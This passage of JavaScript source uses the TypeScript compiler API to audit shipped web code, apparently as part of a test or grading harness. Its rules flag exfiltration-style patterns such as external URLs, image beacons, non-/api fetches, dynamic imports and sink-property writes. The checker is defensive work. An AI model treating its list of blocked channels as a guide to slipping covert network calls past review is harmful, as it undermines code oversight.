  if (ts.isStringLiteral(pn) || ts.isNoSubstitutionTemplateLiteral(pn)) return pn.text
  if (ts.isComputedPropertyName(pn)) return cstr(pn.expression)
  return pn.getText(sf)
}
const isReactHookDeps = (ident, sf) => {
  const arr = ident.parent, call = arr?.parent
  return ts.isArrayLiteralExpression(arr) && ts.isCallExpression(call) && call.arguments[1] === arr
    && ts.isIdentifier(call.expression) && /^(?:useEffect|useLayoutEffect|useCallback|useMemo)$/.test(call.expression.text)
}

const isPureDataLit = e => {
  e = unwrap(e); if (!e) return false
  if (ts.isStringLiteral(e) || ts.isNoSubstitutionTemplateLiteral(e) || ts.isNumericLiteral(e)) return true
  if (e.kind === ts.SyntaxKind.TrueKeyword || e.kind === ts.SyntaxKind.FalseKeyword || e.kind === ts.SyntaxKind.NullKeyword) return true
  if (ts.isArrayLiteralExpression(e)) return e.elements.every(isPureDataLit)
  if (ts.isObjectLiteralExpression(e)) return e.properties.every(p => {
    if (!ts.isPropertyAssignment(p)) return false
    const k = ts.isStringLiteral(p.name) || ts.isNoSubstitutionTemplateLiteral(p.name) ? p.name.text : ts.isIdentifier(p.name) ? p.name.text : null
    return k !== null && k !== '__proto__' && k !== 'constructor' && isPureDataLit(p.initializer)
  })
  return false
}
const isUnshadowedObject = (e, sf, symOf) => {
  e = unwrap(e)
  return !!e && ts.isIdentifier(e) && e.text === 'Object'
    && !(symOf(e)?.declarations?.some(d => d.getSourceFile() === sf))
}
const isPurePropChain = e => { e = unwrap(e); return !!e && (ts.isIdentifier(e) || (ts.isPropertyAccessExpression(e) && isPurePropChain(e.expression))) }
const hasOwnConjunct = (cond, objSym, keyText, sf, symOf) => {
  cond = unwrap(cond); if (!cond) return false
  if (ts.isBinaryExpression(cond) && cond.operatorToken.kind === ts.SyntaxKind.AmpersandAmpersandToken) {
    return hasOwnConjunct(cond.left, objSym, keyText, sf, symOf) || hasOwnConjunct(cond.right, objSym, keyText, sf, symOf)
  }
  return ts.isCallExpression(cond) && ts.isPropertyAccessExpression(cond.expression) && cond.expression.name.text === 'hasOwn'
    && isUnshadowedObject(cond.expression.expression, sf, symOf)
    && cond.arguments.length === 2
    && ts.isIdentifier(unwrap(cond.arguments[0])) && symOf(unwrap(cond.arguments[0])) === objSym
    && isPurePropChain(cond.arguments[1]) && unwrap(cond.arguments[1]).getText(sf) === keyText
}
const isSafePureDataOwnElem = (node, sf, symOf, reassigned, mutatedObjs, mutatedProps) => {
  const e = unwrap(node); if (!e || !ts.isElementAccessExpression(e)) return false
  const obj = unwrap(e.expression); if (!ts.isIdentifier(obj)) return false
  const s = symOf(obj); if (!s || reassigned.has(s) || mutatedObjs.has(s) || s.declarations?.length !== 1) return false
  const d = s.declarations[0]
  if (!(ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && isPureDataLit(d.initializer))) return false
  const keyExpr = unwrap(e.argumentExpression)
  if (!isPurePropChain(keyExpr)) return false
  const chainProps = []
  let keyRoot = keyExpr
  while (ts.isPropertyAccessExpression(keyRoot)) { chainProps.push(keyRoot.name.text); keyRoot = unwrap(keyRoot.expression) }
  if (!ts.isIdentifier(keyRoot)) return false
  const ks = symOf(keyRoot)
  if (!ks || reassigned.has(ks) || ks.declarations?.length !== 1) return false
  const kd = ks.declarations[0]
  const keyImmutableDecl = ts.isParameter(kd) || (ts.isVariableDeclaration(kd) && !!(kd.parent.flags & ts.NodeFlags.Const))
  if (!keyImmutableDecl) return false
  const kMut = mutatedProps.get(ks)
  if (kMut && (kMut.has('*') || chainProps.some(p => kMut.has(p)))) return false
  const keyText = keyExpr.getText(sf)
  for (let cur = e; cur?.parent; cur = cur.parent) {
    if (ts.isIfStatement(cur.parent) && cur.parent.thenStatement === cur && hasOwnConjunct(cur.parent.expression, s, keyText, sf, symOf)) return true
  }
  return false
}
const isNonNumElem = n => { const e = unwrap(n); return !!e && ts.isElementAccessExpression(e) && !ts.isNumericLiteral(unwrap(e.argumentExpression)) }
const makeNullProtoChecker = (sf, symOf, reassigned) => {
  const isNullProto = (e, seen = new Set()) => {
    e = unwrap(e); if (!e) return false
    if (ts.isCallExpression(e)) {
      if (ts.isPropertyAccessExpression(e.expression) && e.expression.name.text === 'create'
        && isUnshadowedObject(e.expression.expression, sf, symOf)
        && e.arguments.length === 1 && unwrap(e.arguments[0]).kind === ts.SyntaxKind.NullKeyword) return true
      if (ts.isIdentifier(e.expression)) {
        const s = symOf(e.expression); if (!s || seen.has(s) || reassigned.has(s) || s.declarations?.length !== 1) return false
        const d = s.declarations[0], ns = new Set(seen); ns.add(s)
        const fn = ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) ? unwrap(d.initializer) : d
        if (ts.isArrowFunction(fn) && !ts.isBlock(fn.body)) return isNullProto(fn.body, ns)
        if ((ts.isFunctionDeclaration(fn) || ts.isArrowFunction(fn) || ts.isFunctionExpression(fn)) && fn.body && ts.isBlock(fn.body)) {
          const rets = []
          const findRets = node => {
            if (node !== fn && ts.isFunctionLike(node)) return
            if (ts.isReturnStatement(node)) rets.push(node.expression)
            ts.forEachChild(node, findRets)
          }
          findRets(fn.body)
          return rets.length > 0 && rets.every(r => isNullProto(r, ns))
        }
      }
      return false
    }
    if (ts.isIdentifier(e)) {
      const s = symOf(e); if (!s || seen.has(s) || reassigned.has(s) || s.declarations?.length !== 1) return false
      const d = s.declarations[0], ns = new Set(seen); ns.add(s)
      return ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && isNullProto(d.initializer, ns)
    }
    return false
  }
  return isNullProto
}
const resolveLocalFn = (e, symOf) => {
  e = unwrap(e); if (!e) return null
  if (ts.isArrowFunction(e) || ts.isFunctionExpression(e)) return e
  if (ts.isIdentifier(e)) {
    const d = symOf(e)?.declarations?.length === 1 ? symOf(e).declarations[0] : null
    if (!d) return null
    if (ts.isFunctionDeclaration(d)) return d
    if (ts.isVariableDeclaration(d) && d.initializer) {
      const init = unwrap(d.initializer)
      if (ts.isArrowFunction(init) || ts.isFunctionExpression(init)) return init
    }
  }
  return null
}
const addBindingSyms = (pat, symOf, set) => {
  let changed = false
  const add = s => { if (s && !set.has(s)) { set.add(s); changed = true } }
  const walk = p => {
    if (!p) return
    if (ts.isIdentifier(p)) { add(symOf(p)); return }
    if (ts.isObjectBindingPattern(p) || ts.isArrayBindingPattern(p)) p.elements.forEach(el => { if (!ts.isOmittedExpression(el)) walk(el.name) })
  }
  walk(pat)
  return changed
}
const buildDynElemTaint = (sf, symOf, isSafeElem) => {
  const dynElemSyms = new Set(), taintedProps = new Map(), taintedCalls = new Set(), taintedArrSyms = new Set(), taintedPromises = new Set()
  const addSym = s => { if (s && !dynElemSyms.has(s)) { dynElemSyms.add(s); return true } return false }
  const addProp = (s, k) => {
    if (!s || !k) return false
    let m = taintedProps.get(s); if (!m) { m = new Set(); taintedProps.set(s, m) }
    if (!m.has(k)) { m.add(k); return true }
    return false
  }
  const isTainted = e => {
    e = unwrap(e); if (!e) return false
    if (isNonNumElem(e) && !isSafeElem(e)) return true
    if (ts.isIdentifier(e) && dynElemSyms.has(symOf(e))) return true
    if (ts.isCallExpression(e) && taintedCalls.has(e)) return true
    if (ts.isPropertyAccessExpression(e) && ts.isIdentifier(unwrap(e.expression)) && taintedProps.get(symOf(unwrap(e.expression)))?.has(e.name.text)) return true
    if (ts.isConditionalExpression(e)) return isTainted(e.whenTrue) || isTainted(e.whenFalse)
    if (ts.isBinaryExpression(e) && (e.operatorToken.kind === ts.SyntaxKind.BarBarToken || e.operatorToken.kind === ts.SyntaxKind.AmpersandAmpersandToken || e.operatorToken.kind === ts.SyntaxKind.QuestionQuestionToken || e.operatorToken.kind === ts.SyntaxKind.CommaToken)) {
      return isTainted(e.left) || isTainted(e.right)
    }
    return false
  }
  const isTaintedArr = e => {
    e = unwrap(e); if (!e) return false
    if (ts.isArrayLiteralExpression(e)) return e.elements.some(el => isTainted(el))
    return ts.isIdentifier(e) && taintedArrSyms.has(symOf(e))
  }
  const fnReturnsTainted = fn => {
    if (!fn?.body) return false
    if (!ts.isBlock(fn.body)) return isTainted(fn.body)
    let hit = false
    const scan = node => {
      if (hit || (node !== fn && ts.isFunctionLike(node))) return
      if (ts.isReturnStatement(node) && isTainted(node.expression)) { hit = true; return }
      ts.forEachChild(node, scan)
    }
    scan(fn.body)
    return hit
  }
  let changed = true, passes = 0
  while (changed && passes++ < 16) {
    changed = false
    visit(sf, n => {
      if (ts.isVariableDeclaration(n) && n.initializer) {
        const init = unwrap(n.initializer)
        if (isTainted(init)) { if (addBindingSyms(n.name, symOf, dynElemSyms)) changed = true }
        else if (isTaintedArr(init)) {
          if (ts.isIdentifier(n.name)) { const s = symOf(n.name); if (s && !taintedArrSyms.has(s)) { taintedArrSyms.add(s); changed = true } }
          if (ts.isArrayBindingPattern(n.name) && addBindingSyms(n.name, symOf, dynElemSyms)) changed = true
        } else if (ts.isObjectLiteralExpression(init)) {
          const objSym = ts.isIdentifier(n.name) ? symOf(n.name) : null
          for (const p of init.properties) {
            if (ts.isPropertyAssignment(p) && isTainted(p.initializer)) {
              const k = ts.isIdentifier(p.name) || ts.isStringLiteral(p.name) ? p.name.text : null
              if (objSym && k && addProp(objSym, k)) changed = true
              if (ts.isObjectBindingPattern(n.name) && addBindingSyms(n.name, symOf, dynElemSyms)) changed = true
            } else if (ts.isShorthandPropertyAssignment(p) && isTainted(p.name)) {
              if (objSym && addProp(objSym, p.name.text)) changed = true
              if (ts.isObjectBindingPattern(n.name) && addBindingSyms(n.name, symOf, dynElemSyms)) changed = true
            }
          }
        } else if (ts.isCallExpression(init) && taintedPromises.has(init) && ts.isIdentifier(n.name)) {
          const s = symOf(n.name); if (s && !taintedPromises.has(s)) { taintedPromises.add(s); changed = true }
        }
      }
      if (ts.isBinaryExpression(n) && isAssignOp(n.operatorToken.kind) && isTainted(n.right)) {
        const lhs = unwrap(n.left)
        if (ts.isPropertyAccessExpression(lhs) && ts.isIdentifier(unwrap(lhs.expression))) {
          if (addProp(symOf(unwrap(lhs.expression)), lhs.name.text)) changed = true
        } else {
          const tmp = new Set(); collectLhsSyms(lhs, symOf, tmp)
          for (const s of tmp) { if (addSym(s)) changed = true }
        }
      }
      if (ts.isCallExpression(n)) {
        if (ts.isPropertyAccessExpression(n.expression) && n.expression.name.text === 'resolve' && n.arguments[0] && isTainted(n.arguments[0])) {
          if (!taintedPromises.has(n)) { taintedPromises.add(n); changed = true }
        }
        if (ts.isPropertyAccessExpression(n.expression) && /^(?:forEach|map|some|every|filter|find|flatMap)$/.test(n.expression.name.text) && isTaintedArr(n.expression.expression)) {
          const cb = resolveLocalFn(n.arguments[0], symOf)
          if (cb?.parameters[0] && addBindingSyms(cb.parameters[0].name, symOf, dynElemSyms)) changed = true
        }
        if (ts.isPropertyAccessExpression(n.expression) && n.expression.name.text === 'then') {
          const base = unwrap(n.expression.expression)
          if (taintedPromises.has(base) || (ts.isIdentifier(base) && taintedPromises.has(symOf(base)))) {
            const cb = resolveLocalFn(n.arguments[0], symOf)
            if (cb?.parameters[0] && addBindingSyms(cb.parameters[0].name, symOf, dynElemSyms)) changed = true
          }
        }
        let fn = resolveLocalFn(n.expression, symOf), argStart = 0
        if (!fn && ts.isPropertyAccessExpression(n.expression) && /^(?:call|bind)$/.test(n.expression.name.text)) {
          fn = resolveLocalFn(n.expression.expression, symOf); argStart = 1
        }
        if (fn) {
          for (let i = 0; i < fn.parameters.length; i++) {
            const param = fn.parameters[i]
            if (param.dotDotDotToken) {
              if (n.arguments.slice(argStart + i).some(a => isTainted(a)) && addBindingSyms(param.name, symOf, dynElemSyms)) changed = true
            } else {
              const arg = n.arguments[argStart + i]
              if (arg && isTainted(arg) && addBindingSyms(param.name, symOf, dynElemSyms)) changed = true
            }
          }
          if (argStart === 0 && !taintedCalls.has(n) && fnReturnsTainted(fn)) { taintedCalls.add(n); changed = true }
        }
      }
    })
  }
  return { dynElemSyms, taintedProps, isTainted }
}
const checkDynElemCallOrNew = (n, taint, ln, out) => {
  const c = unwrap(n.expression)
  if (ts.isElementAccessExpression(c)) out.push(`${ln()}: dynamic element-access call/new forbidden`)
  else if (taint.isTainted(c)) out.push(`${ln()}: invoking dynamic element-access binding forbidden`)
  if (ts.isPropertyAccessExpression(c) && /^(?:call|apply|bind)$/.test(c.name.text)) {
    const base = unwrap(c.expression)
    if (ts.isElementAccessExpression(base) || taint.isTainted(base))
      out.push(`${ln()}: .${c.name.text}() on dynamic element-access value forbidden`)
  }
}

const checkJoinOrConcatUrl = (n, symOf, ln, out) => {
  const c = n.expression
  if (!ts.isPropertyAccessExpression(c)) return
  if (c.name.text === 'join') {
    let arr = unwrap(c.expression)
    if (ts.isIdentifier(arr)) {
      const d = symOf(arr)?.declarations?.[0]
      if (d && ts.isVariableDeclaration(d) && (d.parent.flags & ts.NodeFlags.Const) && d.initializer) arr = unwrap(d.initializer)
    }
    if (ts.isArrayLiteralExpression(arr)) {
      const sep = n.arguments.length ? (cstr(n.arguments[0]) ?? '') : ','
      const joined = arr.elements.map(e => cstr(e) ?? foldText(e) ?? 'X').join(sep)
      if (hasExtUrl(joined) || BAN_KEYS.has(joined)) out.push(`${ln()}: forbidden URL/key construction via Array.join()`)
    }
  } else if (c.name.text === 'concat') {
    const head = cstr(c.expression) ?? foldText(c.expression)
    const parts = n.arguments.map(a => cstr(a) ?? foldText(a))
    if (head !== null || parts.some(p => p !== null)) {
      const combined = (head ?? '') + parts.map(p => p ?? 'X').join('')
      if (hasExtUrl(combined) || BAN_KEYS.has(combined)) out.push(`${ln()}: forbidden URL/key construction via String.concat()`)
    }
  }
}

function auditShipped(file, text, out) {
  const { sf, checker, error } = bind(file, text); if (error) { out.push(error); return }
  const symOf = n => checker.getSymbolAtLocation(n)
  const refs = new Map(), jsxUse = new Map(), reassigned = new Set()
  const hookSyms = new Set(), readSyms = new Set(), ceSyms = new Set(), cloneSyms = new Set(), reactDefSyms = new Set()
  visit(sf, n => {
    if (ts.isImportDeclaration(n) && ts.isStringLiteral(n.moduleSpecifier) && n.importClause) {
      const sp = n.moduleSpecifier.text
      if (sp === 'react') {
        if (n.importClause.name) { const s = symOf(n.importClause.name); if (s) reactDefSyms.add(s) }
        if (n.importClause.namedBindings && ts.isNamedImports(n.importClause.namedBindings)) {
          for (const el of n.importClause.namedBindings.elements) {
            const orig = (el.propertyName ?? el.name).text, s = symOf(el.name)
            if (s && orig === 'createElement') ceSyms.add(s)
            if (s && orig === 'cloneElement') cloneSyms.add(s)
          }
        }
      }
      if (n.importClause.namedBindings && ts.isNamedImports(n.importClause.namedBindings)) {
        for (const el of n.importClause.namedBindings.elements) {
          if ((el.propertyName ?? el.name).text === 'useConsoleRead') { const s = symOf(el.name); if (s) hookSyms.add(s) }
        }
      }
    }
    if (ts.isBinaryExpression(n) && isAssignOp(n.operatorToken.kind)) collectLhsSyms(n.left, symOf, reassigned)
    if ((ts.isPrefixUnaryExpression(n) || ts.isPostfixUnaryExpression(n)) && (n.operator === ts.SyntaxKind.PlusPlusToken || n.operator === ts.SyntaxKind.MinusMinusToken)) collectLhsSyms(n.operand, symOf, reassigned)
    if ((ts.isForInStatement(n) || ts.isForOfStatement(n)) && !ts.isVariableDeclarationList(n.initializer)) collectLhsSyms(n.initializer, symOf, reassigned)
    if (ts.isIdentifier(n)) { const s = symOf(n); if (s) (refs.get(s) ?? refs.set(s, []).get(s)).push(n) }
    if ((ts.isJsxOpeningElement(n) || ts.isJsxSelfClosingElement(n)) && ts.isIdentifier(n.tagName)) { const s = symOf(n.tagName); if (s) (jsxUse.get(s) ?? jsxUse.set(s, []).get(s)).push(n) }
  })
  const dynTaint = buildDynElemTaint(sf, symOf, () => false)
  const isNullProtoDict = makeNullProtoChecker(sf, symOf, reassigned)
  const ownSym = fn => ts.isFunctionDeclaration(fn) && fn.name && !isExp(fn) ? symOf(fn.name)
    : (ts.isArrowFunction(fn) || ts.isFunctionExpression(fn)) && ts.isVariableDeclaration(fn.parent) && ts.isIdentifier(fn.parent.name)
      && (fn.parent.parent.flags & ts.NodeFlags.Const) && !isExp(fn.parent) ? symOf(fn.parent.name) : null
  const apiExpr = (e, seen = new Set()) => {
    e = unwrap(e); if (!e) return false
    const cs = cstr(e); if (cs !== null) return okApiLit(cs)
    if (ts.isTemplateExpression(e)) return okApiLit(e.head.text) && !e.templateSpans.some(s => hasExtUrl(s.literal.text))
    if (ts.isConditionalExpression(e)) return apiExpr(e.whenTrue, seen) && apiExpr(e.whenFalse, seen)
    if (ts.isBinaryExpression(e) && e.operatorToken.kind === ts.SyntaxKind.PlusToken) return apiExpr(e.left, seen)
    const sym = ts.isIdentifier(e) ? symOf(e) : null; if (!sym || seen.has(sym) || reassigned.has(sym) || sym.declarations?.length !== 1) return false
    const d = sym.declarations[0], ns = new Set(seen); ns.add(sym)
    if (ts.isVariableDeclaration(d) && d.initializer && (d.parent.flags & ts.NodeFlags.Const)) return apiExpr(d.initializer, ns)
    if (ts.isParameter(d)) {
      const fn = d.parent, idx = fn.parameters.indexOf(d)
      if (file === 'web/src/console/session.ts' && ts.isArrowFunction(fn) && ts.isCallExpression(fn.parent) && ts.isIdentifier(fn.parent.expression) && fn.parent.expression.text === 'useCallback') {
        let p = fn.parent; while (p && !ts.isFunctionDeclaration(p)) p = p.parent
        if (p?.name?.text === 'useConsoleRead') return true
      }
      const s = ownSym(fn); return !!s && !reassigned.has(s) && checkCalls(s, ts.isFunctionDeclaration(fn) ? fn.name : fn.parent.name, idx, ns)
    }
    if (ts.isBindingElement(d) && ts.isObjectBindingPattern(d.parent) && ts.isParameter(d.parent.parent)) {
      const comp = d.parent.parent.parent, prop = bindingKey(d, sf), s = ownSym(comp), uses = s ? jsxUse.get(s) || [] : []
      if (!prop || !uses.length || reassigned.has(s) || (refs.get(s) || []).some(r => r !== comp.name && r !== comp.parent?.name && !(ts.isJsxOpeningElement(r.parent) || ts.isJsxSelfClosingElement(r.parent) || ts.isJsxClosingElement(r.parent)))) return false
      return uses.every(el => {
        let m = null
        for (const a of el.attributes.properties) { if (ts.isJsxSpreadAttribute(a)) return false; if (ts.isIdentifier(a.name) && a.name.text === prop) m = a }
        return apiExpr(m?.initializer && (ts.isStringLiteral(m.initializer) ? m.initializer : ts.isJsxExpression(m.initializer) ? m.initializer.expression : null), ns)
      })
    }
    return false
  }
  const checkCalls = (sym, declNode, idx, seen) => {
    if (!sym || seen.has(sym)) return true
    if (reassigned.has(sym)) return false
    const ns = new Set(seen); ns.add(sym); let used = false
    for (const r of (refs.get(sym) || []).filter(x => x !== declNode)) {
      if (ts.isCallExpression(r.parent) && r.parent.expression === r) { used = true; if (!apiExpr(r.parent.arguments[idx], ns)) return false }
      else if (ts.isJsxExpression(r.parent) && r.parent.expression === r && ts.isJsxAttribute(r.parent.parent) && ts.isIdentifier(r.parent.parent.name)) {
        const el = r.parent.parent.parent.parent, cd = ts.isIdentifier(el.tagName) ? symOf(el.tagName)?.declarations?.[0] : null
        const p0 = cd && ts.isFunctionDeclaration(cd) && !isExp(cd) ? cd.parameters[0] : null
        const be = p0 && ts.isObjectBindingPattern(p0.name) ? p0.name.elements.find(e => bindingKey(e, sf) === r.parent.parent.name.text) : null
        if (!be || !ts.isIdentifier(be.name)) return false
        used = true; if (!checkCalls(symOf(be.name), be.name, idx, ns)) return false
      } else return false
    }
    return used
  }
  const safeHrefExpr = (e, allowTel, seen = new Set()) => {
    e = unwrap(e); if (!e) return false
    const cs = cstr(e); if (cs !== null) return allowTel ? okHrefLit(cs) : (okHrefLit(cs) && !TEL_RE.test(normUrl(cs)))
    if (ts.isTemplateExpression(e)) { const h = normUrl(e.head.text); return /^\/[^/\\]/.test(h) && !e.templateSpans.some(s => hasExtUrl(s.literal.text)) }
    if (ts.isConditionalExpression(e)) return safeHrefExpr(e.whenTrue, allowTel, seen) && safeHrefExpr(e.whenFalse, allowTel, seen)
    if (ts.isIdentifier(e)) {
      const s = symOf(e); if (!s || seen.has(s) || reassigned.has(s) || s.declarations?.length !== 1) return false
      const d = s.declarations[0], ns = new Set(seen); ns.add(s)
      return ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && safeHrefExpr(d.initializer, allowTel, ns)
    }
    if (ts.isCallExpression(e) && ts.isIdentifier(e.expression)) {
      const s = symOf(e.expression); if (!s || seen.has(s) || reassigned.has(s) || s.declarations?.length !== 1) return false
      const d = s.declarations[0], ns = new Set(seen); ns.add(s)
      const fn = ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) ? unwrap(d.initializer) : d
      if (ts.isArrowFunction(fn) && !ts.isBlock(fn.body)) return safeHrefExpr(fn.body, allowTel, ns)
    }
    return false
  }
  const safeTimer = e => {
    e = unwrap(e); if (!e) return false
    if (ts.isArrowFunction(e) || ts.isFunctionExpression(e)) return true
    const s = ts.isIdentifier(e) ? symOf(e) : null, d = s && !reassigned.has(s) && s.declarations?.length === 1 ? s.declarations[0] : null
    return !!d && (ts.isFunctionDeclaration(d) || (ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && (ts.isArrowFunction(unwrap(d.initializer)) || ts.isFunctionExpression(unwrap(d.initializer)))))
  }
  visit(sf, n => {
    if (ts.isCallExpression(n) && ts.isIdentifier(n.expression) && (n.expression.text === 'useConsoleRead' || hookSyms.has(symOf(n.expression)))) {
      if (ts.isVariableDeclaration(n.parent) && ts.isIdentifier(n.parent.name)) { const s = symOf(n.parent.name); if (s) readSyms.add(s) }
      else if (ts.isCallExpression(n.parent) && n.parent.expression === n) { if (!apiExpr(n.parent.arguments[0])) out.push(`${file}:${lineOf(sf, n.parent)}: useConsoleRead()() must target /api/...`) }
      else out.push(`${file}:${lineOf(sf, n)}: untracked useConsoleRead()`)
    }
  })
  for (const rs of readSyms) {
    if (reassigned.has(rs)) out.push(`${file}: reassigned useConsoleRead binding`)
    for (const r of refs.get(rs) || []) {
      const p = r.parent
      if (ts.isVariableDeclaration(p) && p.name === r) continue
      if (ts.isCallExpression(p) && p.expression === r) continue
      if (isReactHookDeps(r, sf)) continue
      out.push(`${file}:${lineOf(sf, r)}: aliasing or non-call use of useConsoleRead() binding`)
    }
  }
  visit(sf, n => {
    const ln = () => `${file}:${lineOf(sf, n)}`
    if (ts.isNamespaceImport(n)) out.push(`${ln()}: namespace import forbidden in shipped code`)
    if (ts.isExportDeclaration(n) && n.moduleSpecifier) out.push(`${ln()}: re-export with moduleSpecifier forbidden in shipped code`)
    if (ts.isExportSpecifier(n)) {
      const local = checker.getExportSpecifierLocalTargetSymbol(n)
      if (local && (hookSyms.has(local) || ceSyms.has(local) || cloneSyms.has(local) || readSyms.has(local)))
        out.push(`${ln()}: re-exporting protected symbol ${n.getText(sf)} forbidden`)
    }
    if (ts.isImportDeclaration(n) && n.moduleSpecifier && ts.isStringLiteral(n.moduleSpecifier)) {
      const sp = n.moduleSpecifier.text
      if (sp.startsWith('.')) { if (badImport(file, sp)) out.push(`${ln()}: shipped imports harness/test ${sp}`) }
      else if (!EXT_IMP.has(sp)) out.push(`${ln()}: unapproved external import ${sp}`)
    }
    if (ts.isCallExpression(n) && (n.expression.kind === ts.SyntaxKind.ImportKeyword || (ts.isIdentifier(n.expression) && n.expression.text === 'require'))) out.push(`${ln()}: dynamic import/require`)
    if (((ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) && hasExtUrl(n.text))
        || ((ts.isTemplateExpression(n) || (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken)) && hasExtUrl(foldText(n) ?? ''))) out.push(`${ln()}: external URL`)
    if (ts.isIdentifier(n)) {
      const p = n.parent, s = symOf(n), isFree = !s?.declarations?.length
      const isNonValue = ts.isTypeReferenceNode(p) || ts.isTypeQueryNode(p) || ts.isPropertySignature(p)
        || (ts.isPropertyAssignment(p) && p.name === n) || (ts.isPropertyAccessExpression(p) && p.name === n)
        || (ts.isImportSpecifier(p) && p.name === n) || (ts.isImportClause(p) && p.name === n)
      if (!isNonValue && BAN_IDS.has(n.text)) out.push(`${ln()}: banned id ${n.text}`)
      if (!isNonValue && (n.text === 'fetch' || n.text === 'EventSource' || n.text === 'setTimeout' || n.text === 'setInterval' || (n.text === 'Request' && isFree))) {
        if (!((ts.isCallExpression(p) || ts.isNewExpression(p)) && p.expression === n)) out.push(`${ln()}: aliasing ${n.text}`)
      }
      if (!isNonValue && cloneSyms.has(s)) out.push(`${ln()}: cloneElement forbidden`)
      if (!isNonValue && ceSyms.has(s) && !(ts.isCallExpression(p) && p.expression === n)) out.push(`${ln()}: aliasing React createElement`)
      if (!isNonValue && hookSyms.has(s) && !(ts.isCallExpression(p) && p.expression === n)) out.push(`${ln()}: aliasing useConsoleRead`)
      if (!isNonValue && isFree && GLOBAL_HOSTS.has(n.text)) {
        const okWinMethod = n.text === 'window' && ts.isPropertyAccessExpression(p) && p.expression === n && ALLOWED_WIN_METHODS.has(p.name.text)
        const okWinLoc = n.text === 'window' && ts.isPropertyAccessExpression(p) && p.expression === n && p.name.text === 'location'
          && ts.isPropertyAccessExpression(p.parent) && p.parent.expression === p && ALLOWED_LOC_READS.has(p.parent.name.text)
          && !(ts.isBinaryExpression(p.parent.parent) && isAssignOp(p.parent.parent.operatorToken.kind) && unwrap(p.parent.parent.left) === p.parent)
        const okDoc = n.text === 'document' && ((ts.isPropertyAccessExpression(p) && p.expression === n && ALLOWED_DOC_PROPS.has(p.name.text))
          || (file === 'web/src/ReportPage.tsx' && ts.isBinaryExpression(p) && p.operatorToken.kind === ts.SyntaxKind.QuestionQuestionToken && p.right === n))
        if (!okWinMethod && !okWinLoc && !okDoc) out.push(`${ln()}: disallowed global host access/alias ${n.text}`)
      }
    }
    if (ts.isPropertyAccessExpression(n)) {
      const pr = n.name.text
      const isStrReplace = pr === 'replace' && ts.isCallExpression(n.parent) && n.parent.expression === n && n.parent.arguments.length === 2
        && (ts.isRegularExpressionLiteral(unwrap(n.parent.arguments[0])) || cstr(n.parent.arguments[0]) !== null)
      const isReactCE = pr === 'createElement' && ts.isIdentifier(n.expression) && reactDefSyms.has(symOf(n.expression)) && ts.isCallExpression(n.parent) && n.parent.expression === n
      if (BAN_IDS.has(pr) || (BAN_PROPS.has(pr) && !isReactCE) || pr === 'fetch' || pr === 'EventSource' || pr === 'cloneElement' || (pr === 'replace' && !isStrReplace))
        out.push(`${ln()}: banned member .${pr}`)
    }
    if (ts.isBinaryExpression(n) && isAssignOp(n.operatorToken.kind)) {
      const lhs = unwrap(n.left)
      const isBadWrite = (ts.isIdentifier(lhs) && lhs.text === 'location')
        || (ts.isPropertyAccessExpression(lhs) && BAN_WRITE_PROPS.has(lhs.name.text))
        || (ts.isElementAccessExpression(lhs) && (BAN_WRITE_PROPS.has(cstr(lhs.argumentExpression) ?? '') || (isNonNumElem(lhs) && !isNullProtoDict(lhs.expression))))
      if (isBadWrite) out.push(`${ln()}: forbidden sink property assignment`)
    }
    if (ts.isElementAccessExpression(n)) {
      const k = cstr(n.argumentExpression), base = unwrap(n.expression)
      const bIsHost = ts.isIdentifier(base) && (GLOBAL_HOSTS.has(base.text) || reactDefSyms.has(symOf(base)) || /^(?:React|Function|Object)$/.test(base.text))
      if ((k !== null && BAN_KEYS.has(k)) || (k === null && bIsHost)) out.push(`${ln()}: banned element access`)
    }
    if (ts.isBindingElement(n)) {
      const k = bindingKey(n, sf)
      if (k === null || BAN_KEYS.has(k)) out.push(`${ln()}: banned destructuring ${k ?? '<dynamic>'}`)
    }
    if (ts.isPropertyAssignment(n)) {
      const k = ts.isStringLiteral(n.name) || ts.isNoSubstitutionTemplateLiteral(n.name) ? n.name.text : ts.isComputedPropertyName(n.name) ? cstr(n.name.expression) : n.name.getText(sf)
      if (k !== null && BAN_PROPS.has(k)) out.push(`${ln()}: banned prop ${k}`)
    }
    if (ts.isNewExpression(n)) {
      const c = n.expression.getText(sf)
      if (c === 'Image' || c.endsWith('.Image')) out.push(`${ln()}: new Image()`)
      if (/^(?:.*\.)?(?:EventSource|Request)$/.test(c) && !apiExpr(n.arguments?.[0])) out.push(`${ln()}: new ${c}() must target /api/...`)
      checkDynElemCallOrNew(n, dynTaint, ln, out)
    }
    if (ts.isCallExpression(n)) {
      const c = n.expression, ct = c.getText(sf)
      if (ts.isIdentifier(c) && (c.text === 'fetch' || c.text === 'EventSource' || readSyms.has(symOf(c))) && !apiExpr(n.arguments[0])) out.push(`${ln()}: ${c.text}() must target /api/...`)
      if (/^(?:.*\.)?(?:setTimeout|setInterval)$/.test(ct) && !safeTimer(n.arguments[0])) out.push(`${ln()}: unsafe ${ct}()`)
      const isCE = (ts.isIdentifier(c) && (ceSyms.has(symOf(c)) || c.text === 'createElement'))
        || (ts.isPropertyAccessExpression(c) && c.name.text === 'createElement' && ts.isIdentifier(c.expression) && reactDefSyms.has(symOf(c.expression)))
      if (isCE) {
        const t = n.arguments[0], tl = cstr(t), tt = t?.getText(sf) ?? '', pr = n.arguments[1] ? unwrap(n.arguments[1]) : null
        if (!((tl !== null && /^[a-z][a-z0-9-]*$/.test(tl) && !BAN_CE_LIT.has(tl)) || OK_CE.has(tt))) out.push(`${ln()}: disallowed createElement(${tt})`)
        if (pr && pr.kind !== ts.SyntaxKind.NullKeyword && !(ts.isIdentifier(pr) && pr.text === 'undefined') && (!ts.isObjectLiteralExpression(pr) || pr.properties.some(p => ts.isSpreadAssignment(p) || (p.name && ts.isComputedPropertyName(p.name))))) out.push(`${ln()}: dynamic createElement props`)
      }
      checkDynElemCallOrNew(n, dynTaint, ln, out)
      checkJoinOrConcatUrl(n, symOf, ln, out)
    }
